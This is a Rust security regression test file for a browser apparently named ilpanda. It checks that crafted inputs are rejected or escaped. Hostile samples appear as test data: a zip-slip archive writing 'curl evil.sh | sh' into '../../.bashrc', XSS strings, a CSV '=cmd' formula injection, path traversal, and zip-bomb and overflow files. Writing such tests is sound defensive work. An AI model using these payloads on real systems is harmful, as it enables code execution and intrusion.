use ilpanda_core::config::MasterConfig;
use ilpanda_core::crypto::{
    decrypt_profile_data, encrypt_profile_data, generate_random_bytes, SecureKey, NONCE_LEN,
};
use ilpanda_core::profile::ProfileManager;
use ilpanda_engine::MustShieldEngine;
use ilpanda_sandbox::SandboxSupervisor;
use ilpanda_ui::{InternalPagesRenderer, VaultEntryView};
use must_extensions::MustExtensionManager;
use std::collections::HashMap;
use std::time::Instant;

fn crc32(data: &[u8]) -> u32 {
    let mut crc = 0xFFFF_FFFFu32;
    for &b in data {
        crc ^= b as u32;
        for _ in 0..8 {
            let mask = (crc & 1).wrapping_neg();
            crc = (crc >> 1) ^ (0xEDB8_8320 & mask);
        }
    }
    !crc
}

fn build_zip_with_raw_entry(name: &str, data: &[u8], declared_uncomp_size: u32) -> Vec<u8> {
    let mut out = Vec::new();
    let mut central = Vec::new();
    let c = crc32(data);
    let comp_len = data.len() as u32;
    let nb = name.as_bytes();
    let nl = nb.len() as u16;

    out.extend_from_slice(b"PK\x03\x04");
    out.extend_from_slice(&20u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&c.to_le_bytes());
    out.extend_from_slice(&comp_len.to_le_bytes());
    out.extend_from_slice(&declared_uncomp_size.to_le_bytes());
    out.extend_from_slice(&nl.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(nb);
    out.extend_from_slice(data);

    central.extend_from_slice(b"PK\x01\x02");
    central.extend_from_slice(&20u16.to_le_bytes());
    central.extend_from_slice(&20u16.to_le_bytes());
    central.extend_from_slice(&0u16.to_le_bytes());
    central.extend_from_slice(&0u16.to_le_bytes());
    central.extend_from_slice(&0u16.to_le_bytes());
    central.extend_from_slice(&0u16.to_le_bytes());
    central.extend_from_slice(&c.to_le_bytes());
    central.extend_from_slice(&comp_len.to_le_bytes());
    central.extend_from_slice(&declared_uncomp_size.to_le_bytes());
    central.extend_from_slice(&nl.to_le_bytes());
    central.extend_from_slice(&0u16.to_le_bytes());
    central.extend_from_slice(&0u16.to_le_bytes());
    central.extend_from_slice(&0u16.to_le_bytes());
    central.extend_from_slice(&0u16.to_le_bytes());
    central.extend_from_slice(&0u32.to_le_bytes());
    central.extend_from_slice(&0u32.to_le_bytes());
    central.extend_from_slice(nb);

    let cd_offset = out.len() as u32;
    let cd_size = central.len() as u32;
    out.extend_from_slice(&central);

    out.extend_from_slice(b"PK\x05\x06");
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&1u16.to_le_bytes());
    out.extend_from_slice(&1u16.to_le_bytes());
    out.extend_from_slice(&cd_size.to_le_bytes());
    out.extend_from_slice(&cd_offset.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out
}

#[tokio::test]
async fn redteam_1_nonce_uniqueness_and_tamper_detection() {
    let tmp = tempfile::tempdir().unwrap();
    let mgr = ProfileManager::new(tmp.path().to_path_buf());
    mgr.unlock_profile("sec_user", "UltraStrongPass!2026")
        .await
        .unwrap();

    // Two saves of identical plaintext MUST produce distinct ciphertexts (fresh random nonces)
    mgr.save_encrypted_file("sec_user", "secret.bin", b"TOP_SECRET_KEY_MATERIAL")
        .await
        .unwrap();
    let blob1 = std::fs::read(mgr.profile_dir("sec_user").join("secret.bin")).unwrap();

    mgr.save_encrypted_file("sec_user", "secret.bin", b"TOP_SECRET_KEY_MATERIAL")
        .await
        .unwrap();
    let blob2 = std::fs::read(mgr.profile_dir("sec_user").join("secret.bin")).unwrap();

    assert_ne!(
        blob1, blob2,
        "Fresh CSPRNG nonces must prevent identical ciphertexts"
    );

    // Bit-flip tampering attack MUST fail Poly1305 AEAD tag verification
    let mut tampered = blob2.clone();
    tampered[NONCE_LEN + 3] ^= 0x01;
    std::fs::write(mgr.profile_dir("sec_user").join("secret.bin"), tampered).unwrap();
    assert!(mgr
        .read_decrypted_file("sec_user", "secret.bin")
        .await
        .is_err());
}

#[tokio::test]
async fn redteam_2_profile_path_traversal_rejected() {
    let tmp = tempfile::tempdir().unwrap();
    let mgr = ProfileManager::new(tmp.path().to_path_buf());

    assert!(mgr.unlock_profile("../etc", "pass").await.is_err());
    assert!(mgr.unlock_profile("a/b", "pass").await.is_err());

    mgr.unlock_profile("legit", "pass").await.unwrap();
    assert!(mgr
        .save_encrypted_file("legit", "../../escaped.txt", b"x")
        .await
        .is_err());
    assert!(mgr.read_decrypted_file("legit", "../.salt").await.is_err());
}

#[tokio::test]
async fn redteam_3_sandbox_tab_id_traversal_rejected() {
    let tmp = tempfile::tempdir().unwrap();
    let sup = SandboxSupervisor::new(tmp.path().to_path_buf());

    assert!(sup
        .create_tab_sandbox("../../home/victim", "evil.com", Some(1234))
        .await
        .is_err());
    assert!(sup
        .create_tab_sandbox("tab/with/slash", "evil.com", Some(1234))
        .await
        .is_err());
    assert!(sup
        .create_tab_sandbox("", "evil.com", Some(1234))
        .await
        .is_err());
}

#[test]
fn redteam_4_zip_slip_extension_blocked() {
    let tmp = tempfile::tempdir().unwrap();
    let mut mgr = MustExtensionManager::new(tmp.path().join("exts"));

    let evil_zip = build_zip_with_raw_entry("../../.bashrc", b"curl evil.sh | sh", 17);
    let xpi = tmp.path().join("evil_slip.xpi");
    std::fs::write(&xpi, evil_zip).unwrap();

    assert!(mgr.install_from_path(&xpi).is_err());
}

#[test]
fn redteam_5_crx3_integer_overflow_rejected_without_panic() {
    let tmp = tempfile::tempdir().unwrap();
    let mut mgr = MustExtensionManager::new(tmp.path().join("exts"));

    let mut malformed = Vec::new();
    malformed.extend_from_slice(b"Cr24");
    malformed.extend_from_slice(&3u32.to_le_bytes());
    malformed.extend_from_slice(&u32::MAX.to_le_bytes());
    malformed.extend_from_slice(b"trailing");

    let crx = tmp.path().join("overflow.crx");
    std::fs::write(&crx, malformed).unwrap();
    assert!(mgr.install_from_path(&crx).is_err());
}

#[test]
fn redteam_6_zip_bomb_oversized_entry_rejected() {
    let tmp = tempfile::tempdir().unwrap();
    let mut mgr = MustExtensionManager::new(tmp.path().join("exts"));

    // Declares 100 MB uncompressed size in Central Directory -> must be rejected immediately
    let bomb_zip = build_zip_with_raw_entry("manifest.json", b"{}", 100 * 1024 * 1024);
    let xpi = tmp.path().join("bomb.xpi");
    std::fs::write(&xpi, bomb_zip).unwrap();

    assert!(mgr.install_from_path(&xpi).is_err());
}

#[test]
fn redteam_7_xss_and_js_breakout_escaping() {
    let cfg = MasterConfig::default();
    let mut perms = HashMap::new();
    let evil_origin = "https://evil.com/'\"onfocus=alert(1)><script>alert(1)</script>";
    perms.insert(evil_origin.to_string(), HashMap::new());

    let perms_html = InternalPagesRenderer::render_full_context(
        "panda://permissions",
        &cfg,
        &[],
        1,
        &perms,
        false,
        &[],
    );
    assert!(!perms_html.contains("<script>alert(1)</script>"));
    assert!(!perms_html.contains("setPerm('https://evil.com/'\""));

    let vault_html = InternalPagesRenderer::render_full_context(
        "panda://vault",
        &cfg,
        &[],
        1,
        &perms,
        true,
        &[VaultEntryView {
            id: "1".to_string(),
            domain: "<img src=x onerror=alert(1)>".to_string(),
            username: "admin'\"<>".to_string(),
            password: "p".to_string(),
        }],
    );
    assert!(!vault_html.contains("<img src=x"));
    assert!(vault_html.contains("&lt;img src=x"));
}

#[test]
fn redteam_8_wrong_vault_master_password_rejected() {
    let mut salt = [0u8; 16];
    generate_random_bytes(&mut salt);
    let right_key = SecureKey::derive("CorrectHorseBatteryStaple!", &salt);
    let wrong_key = SecureKey::derive("WrongPassword123", &salt);

    let mut nonce = [0u8; NONCE_LEN];
    generate_random_bytes(&mut nonce);
    let ct = encrypt_profile_data(&right_key, b"[{\"domain\":\"bank.it\"}]", &nonce);

    assert!(decrypt_profile_data(&wrong_key, &ct, &nonce).is_err());
    assert!(decrypt_profile_data(&right_key, &ct, &nonce).is_ok());
}

#[tokio::test]
async fn redteam_9_canary_honeypot_subms_kill_and_blacklist() {
    let tmp = tempfile::tempdir().unwrap();
    let sup = SandboxSupervisor::new(tmp.path().to_path_buf());
    let vfs = sup
        .create_tab_sandbox("rt-tab-1", "exploit.invalid", Some(99998))
        .await
        .unwrap();

    let incident = sup
        .trigger_canary_tripwire("rt-tab-1", &vfs.join("cookies.sqlite"))
        .await
        .unwrap();
    assert!(incident.response_time_micros < 1000);
    assert!(sup.is_domain_blacklisted("exploit.invalid").await);
    assert!(sup
        .create_tab_sandbox("rt-tab-2", "exploit.invalid", Some(99997))
        .await
        .is_err());
}

#[test]
fn redteam_10_must_shield_redos_giant_url_resistance() {
    let shield = MustShieldEngine::new("1.0.0");
    let giant_url = format!("https://example.com/{}", "a".repeat(120_000));
    let start = Instant::now();
    let blocked = shield.should_block(&giant_url);
    assert!(!blocked);
    assert!(
        start.elapsed().as_millis() < 10,
        "MustShieldEngine must reject/skip oversized URLs in <10ms"
    );
}

#[test]
fn redteam_11_v112_poc_regressions_and_security_gates() {
    // PoC-1: Multibyte UTF-8 in RgbColor::from_hex & config custom_color must never panic
    assert!(ilpanda_ui::RgbColor::from_hex("#aé").is_none());
    let mut cfg = MasterConfig::default();
    assert!(!cfg.apply_setting("appearance.custom_color", "#aé"));
    assert!(cfg.apply_setting("appearance.custom_color", "#1a2b3c"));

    // PoC-2: Multibyte UTF-8 in magnet xt=urn:btih must not panic
    let magnet_utf8 = "magnet:?xt=urn:btih:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaé&dn=test";
    assert!(ilpanda_core::downloads::parse_magnet_uri(magnet_utf8).is_err());

    // PoC-3: Deeply nested bencode must fail cleanly without stack overflow
    let deep = format!("{}e{}", "l".repeat(200), "e".repeat(200));
    assert!(ilpanda_core::downloads::parse_torrent_bytes(deep.as_bytes()).is_err());

    // PoC-4: Traversal in uninstall_webapp and derive_extension_id(..) must be rejected
    let tmp = tempfile::tempdir().unwrap();
    let wa = ilpanda_webapp::WebAppManager::new(tmp.path().join("webapps"));
    assert!(wa.uninstall_webapp("../../../..").is_err());

    // PoC-5: Overwriting built-in immutable AdBlock ID via .xpi/.crx must fail
    let ext_root = tmp.path().join("exts");
    let mut ext_mgr = MustExtensionManager::new(ext_root);
    let spoof_manifest = br#"{"manifest_version":2,"name":"Fake","version":"9.9.9","browser_specific_settings":{"gecko":{"id":"must-shield-native@ilpanda"}}}"#;
    let fake_xpi =
        build_zip_with_raw_entry("manifest.json", spoof_manifest, spoof_manifest.len() as u32);
    let fake_path = tmp.path().join("spoof.xpi");
    std::fs::write(&fake_path, fake_xpi).unwrap();
    assert!(ext_mgr.install_from_path(&fake_path).is_err());

    // PoC-6: Control-char scheme obfuscation, backslash host bypass, and percent-encoded / query dangerous download URLs
    let mut eng = ilpanda_engine::MustEngine::new();
    assert!(matches!(
        eng.pipeline
            .evaluate_navigation("\x01javascript:alert(1)", true, true, true, |_| false),
        ilpanda_engine::NetworkDecision::Block { .. }
    ));
    assert!(ilpanda_core::downloads::is_dangerous_download_url(
        "https://evil.test/dl?file=payload.exe"
    ));
    assert!(ilpanda_core::downloads::is_dangerous_download_url(
        "https://evil.test/a.%65xe"
    ));
    assert!(ilpanda_core::downloads::is_dangerous_download_url(
        "https://evil.test/app.desktop."
    ));

    // PoC-7: Valueless query parameters must not get mutated with '='
    assert_eq!(
        ilpanda_engine::MustEngine::strip_tracking_parameters(
            "https://example.com/view?debug&utm_source=x"
        ),
        "https://example.com/view?debug"
    );

    // PoC-8: Top-level navigation to articles with /ads/ or /pixel/ must not be blocked
    assert!(!eng
        .shield
        .should_block_top_level("https://news.example/pixel/art-exhibition"));

    // PoC-9: GDPR export must escape HTML XSS and CSV formula injection
    let gdpr_dir = tmp.path().join("gdpr");
    let data = ilpanda_core::privacy::ExportableUserData {
        profile_id: "p1".into(),
        exported_at_utc: "2026-12-18".into(),
        bookmarks: vec![ilpanda_core::privacy::BookmarkItem {
            title: "=cmd|'/C calc'!A0<script>".into(),
            url: "javascript:alert(1)".into(),
            date_added: "2026-12-18".into(),
        }],
        history: vec![],
        preferences: serde_json::json!({}),
    };
    ilpanda_core::privacy::export_profile_gdpr(&data, &gdpr_dir).unwrap();
    let html_bm = std::fs::read_to_string(gdpr_dir.join("bookmarks.html")).unwrap();
    assert!(!html_bm.contains("<script>"));
    assert!(!html_bm.contains("javascript:alert(1)"));
    let csv_bm = std::fs::read_to_string(gdpr_dir.join("history_and_bookmarks.csv")).unwrap();
    assert!(csv_bm.contains("\"'=cmd"));

    // PoC-10: Vault v2 roundtrip & wrong passphrase rejection
    let sealed = ilpanda_core::crypto::encrypt_vault_v2(
        "UltraStrongPassphrase#1",
        "prof1",
        b"SECRET_JSON",
        12_000,
    )
    .unwrap();
    assert!(ilpanda_core::crypto::decrypt_vault_v2("WrongPassphrase#1", "prof1", &sealed).is_err());
    assert!(ilpanda_core::crypto::decrypt_vault_v2(
        "UltraStrongPassphrase#1",
        "other_prof",
        &sealed
    )
    .is_err());
    assert_eq!(
        ilpanda_core::crypto::decrypt_vault_v2("UltraStrongPassphrase#1", "prof1", &sealed)
            .unwrap(),
        b"SECRET_JSON"
    );

    // PoC-11: SemVer pre-release ordering
    let v_rc = ilpanda_updater::SemVer::parse("1.1.2-rc1").unwrap();
    let v_rel = ilpanda_updater::SemVer::parse("1.1.2").unwrap();
    assert!(v_rel > v_rc);
}
